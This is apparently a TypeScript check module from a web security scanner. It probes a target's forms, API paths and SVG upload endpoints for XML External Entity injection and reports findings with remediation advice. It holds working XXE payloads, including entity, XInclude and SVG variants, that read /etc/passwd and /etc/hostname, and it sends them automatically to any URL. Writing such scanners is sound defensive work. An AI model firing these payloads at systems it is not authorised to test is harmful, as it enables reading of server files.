import type { Finding } from "../types";
import {
  makeFinding,
  safeFetch,
  extractForms,
  runWithConcurrency,
} from "../utils";

const XXE_PAYLOADS = [
  {
    label: "XXE file read (/etc/passwd)",
    body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`,
  },
  {
    label: "XXE file read (/etc/hostname)",
    body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>`,
  },
  {
    label: "XInclude file read",
    body: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`,
  },
];

const FILE_CONTENT_PATTERNS = [
  /root:x:0:0/,
  /daemon:x:\d/,
  /bin\/bash/,
  /bin\/sh/,
  /\/home\//,
  /nologin$/m,
];

const XML_ERROR_PATTERNS = [
  /XML\s*pars(er|ing)/i,
  /SAXParse/i,
  /lxml\.etree/i,
  /simplexml/i,
  /DOMDocument/i,
  /XMLReader/i,
  /xerces/i,
  /expat\s*error/i,
  /JAXP/i,
  /org\.xml\.sax/i,
  /javax\.xml/i,
  /unterminated entity/i,
  /entity.*not.*defined/i,
  /DOCTYPE.*not.*allowed/i,
  /external.*entity/i,
  /ENTITY.*forbidden/i,
];

const COMMON_API_PATHS = [
  "/api", "/api/v1", "/api/v2", "/graphql",
  "/soap", "/ws", "/service", "/xmlrpc",
  "/rpc", "/wsdl",
];

const SVG_UPLOAD_PATHS = [
  "/upload", "/api/upload", "/api/files", "/api/images",
  "/api/media", "/api/avatar", "/api/logo",
];

export async function checkXxe(url: string): Promise<Finding[]> {
  const findings: Finding[] = [];
  const testedEndpoints = new Set<string>();

  // Fetch the page to discover forms and API endpoints
  let html = "";
  try {
    const resp = await safeFetch(url);
    html = await resp.text();
  } catch {
    return findings;
  }

  const baseUrl = new URL(url);
  const origin = baseUrl.origin;

  // Collect endpoints to test
  const endpoints: string[] = [];

  // Add the target URL itself
  endpoints.push(url);

  // Add discovered form actions (POST forms)
  const forms = extractForms(html, url);
  for (const form of forms) {
    if (form.method === "POST") {
      endpoints.push(form.action);
    }
  }

  // Add common API paths
  for (const apiPath of COMMON_API_PATHS) {
    endpoints.push(`${origin}${apiPath}`);
  }

  const tasks: (() => Promise<void>)[] = [];

  for (const endpoint of endpoints) {
    const endpointKey = endpoint;
    if (testedEndpoints.has(endpointKey)) continue;
    testedEndpoints.add(endpointKey);

    // Step 1: Check if the endpoint accepts XML
    tasks.push(async () => {
      try {
        const probeResp = await safeFetch(endpoint, {
          method: "POST",
          headers: { "Content-Type": "application/xml" },
          body: "<root>test</root>",
        });
        const probeBody = await probeResp.text();
        const probeStatus = probeResp.status;

        // If server responds with something other than 404/405, it may process XML
        const acceptsXml =
          probeStatus !== 404 &&
          probeStatus !== 405 &&
          probeStatus !== 501;

        // Check for XML parsing errors in the probe response (indicates XML processing)
        let xmlParsingDetected = false;
        for (const pattern of XML_ERROR_PATTERNS) {
          if (pattern.test(probeBody)) {
            xmlParsingDetected = true;
            findings.push(
              makeFinding({
                severity: "HIGH",
                category: "XXE",
                title: `XML parsing detected at ${endpoint}`,
                description: `The endpoint ${endpoint} processes XML input and returned XML parser error messages. This endpoint should be tested for XXE vulnerabilities.`,
                evidence: `POST ${endpoint} with Content-Type: application/xml returned XML parsing error matching: ${pattern.source}`,
                remediation:
                  "Disable external entity processing in the XML parser. For Java: set XMLConstants.FEATURE_SECURE_PROCESSING. For PHP: use libxml_disable_entity_loader(true). For Python: use defusedxml library.",
                cwe_id: "CWE-611",
              })
            );
            break;
          }
        }

        if (!acceptsXml && !xmlParsingDetected) return;

        // Step 2: Test XXE payloads
        for (const payload of XXE_PAYLOADS) {
          try {
            const xxeResp = await safeFetch(endpoint, {
              method: "POST",
              headers: { "Content-Type": "application/xml" },
              body: payload.body,
            });
            const xxeBody = await xxeResp.text();

            // Check for file content in response
            for (const filePattern of FILE_CONTENT_PATTERNS) {
              if (filePattern.test(xxeBody)) {
                findings.push(
                  makeFinding({
                    severity: "CRITICAL",
                    category: "XXE",
                    title: `XXE file read confirmed at ${endpoint}`,
                    description: `The endpoint ${endpoint} is vulnerable to XML External Entity injection. The payload "${payload.label}" successfully read local file content from the server.`,
                    evidence: `POST ${endpoint} with XXE payload returned file content matching: ${filePattern.source}. Payload: ${payload.label}`,
                    remediation:
                      "Disable external entity processing and DTD processing in the XML parser. Use safe XML parsing libraries. For Java: setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true). For PHP: libxml_disable_entity_loader(true). For Python: use defusedxml.",
                    cwe_id: "CWE-611",
                  })
                );
                return; // Stop testing this endpoint on confirmed vulnerability
              }
            }

            // Check for XXE-specific errors indicating entity processing was attempted
            for (const errPattern of XML_ERROR_PATTERNS) {
              if (
                errPattern.test(xxeBody) &&
                (xxeBody.toLowerCase().includes("entity") ||
                  xxeBody.toLowerCase().includes("dtd") ||
                  xxeBody.toLowerCase().includes("doctype"))
              ) {
                findings.push(
                  makeFinding({
                    severity: "HIGH",
                    category: "XXE",
                    title: `XXE entity processing attempted at ${endpoint}`,
                    description: `The endpoint ${endpoint} attempted to process XML entities from the XXE payload. While the file read may not have succeeded, the XML parser is processing DTD/entity declarations, which may be exploitable with different payloads or out-of-band techniques.`,
                    evidence: `POST ${endpoint} with "${payload.label}" triggered entity-related XML error`,
                    remediation:
                      "Disable external entity processing and DTD processing in the XML parser completely.",
                    cwe_id: "CWE-611",
                  })
                );
                return;
              }
            }
          } catch {
            // Skip individual payload errors
          }
        }
      } catch {
        // Skip endpoint errors
      }
    });

    // Step 3: Try Content-Type switch (JSON endpoint with XML)
    tasks.push(async () => {
      try {
        // First check if it's a JSON endpoint
        const jsonResp = await safeFetch(endpoint, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: '{"test":"value"}',
        });
        const jsonStatus = jsonResp.status;

        if (jsonStatus === 404 || jsonStatus === 405) return;

        // Try switching to XML
        const xxePayload = `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><test>value</test></root>`;
        const xmlResp = await safeFetch(endpoint, {
          method: "POST",
          headers: { "Content-Type": "application/xml" },
          body: xxePayload,
        });
        const xmlBody = await xmlResp.text();

        for (const filePattern of FILE_CONTENT_PATTERNS) {
          if (filePattern.test(xmlBody)) {
            findings.push(
              makeFinding({
                severity: "CRITICAL",
                category: "XXE",
                title: `XXE via Content-Type switch at ${endpoint}`,
                description: `The JSON endpoint ${endpoint} also accepts XML input. When the Content-Type was switched to application/xml with an XXE payload, the server returned local file content. This is a critical vulnerability.`,
                evidence: `POST ${endpoint} with Content-Type switched from application/json to application/xml returned file content`,
                remediation:
                  "Enforce strict Content-Type validation. Only accept expected content types. Disable XML entity processing.",
                cwe_id: "CWE-611",
              })
            );
            return;
          }
        }

        // Check if XML was processed at all
        for (const errPattern of XML_ERROR_PATTERNS) {
          if (errPattern.test(xmlBody)) {
            findings.push(
              makeFinding({
                severity: "MEDIUM",
                category: "XXE",
                title: `JSON endpoint accepts XML at ${endpoint}`,
                description: `The JSON endpoint ${endpoint} also processes XML input when the Content-Type header is changed. This content-type confusion may be exploitable for XXE attacks.`,
                evidence: `POST ${endpoint} with Content-Type: application/xml was processed (XML parser error detected)`,
                remediation:
                  "Enforce strict Content-Type validation on all endpoints. Reject unexpected content types. Disable XML external entity processing.",
                cwe_id: "CWE-611",
              })
            );
            return;
          }
        }
      } catch {
        // Skip
      }
    });
  }

  // Step 4: Check for SVG upload endpoints that might parse XML
  for (const svgPath of SVG_UPLOAD_PATHS) {
    const svgEndpoint = `${origin}${svgPath}`;
    tasks.push(async () => {
      try {
        const svgPayload = `<?xml version="1.0" standalone="yes"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg"><text font-size="16" x="0" y="16">&xxe;</text></svg>`;

        const boundary = "----FormBoundary" + Math.random().toString(36).substring(2);
        const body = [
          `--${boundary}`,
          'Content-Disposition: form-data; name="file"; filename="test.svg"',
          "Content-Type: image/svg+xml",
          "",
          svgPayload,
          `--${boundary}--`,
        ].join("\r\n");

        const resp = await safeFetch(svgEndpoint, {
          method: "POST",
          headers: { "Content-Type": `multipart/form-data; boundary=${boundary}` },
          body,
        });
        const respBody = await resp.text();

        if (resp.status !== 404 && resp.status !== 405) {
          for (const filePattern of FILE_CONTENT_PATTERNS) {
            if (filePattern.test(respBody)) {
              findings.push(
                makeFinding({
                  severity: "CRITICAL",
                  category: "XXE",
                  title: `XXE via SVG upload at ${svgEndpoint}`,
                  description: `The upload endpoint ${svgEndpoint} processes SVG files and is vulnerable to XXE. A malicious SVG with entity declarations successfully read server files.`,
                  evidence: `POST ${svgEndpoint} with SVG XXE payload returned file content`,
                  remediation:
                    "Sanitize uploaded SVG files by stripping DTD declarations and external entities. Use a safe SVG sanitization library. Consider converting SVGs to a raster format on upload.",
                  cwe_id: "CWE-611",
                })
              );
              return;
            }
          }
        }
      } catch {
        // Skip
      }
    });
  }

  await runWithConcurrency(tasks, 5);
  return findings;
}
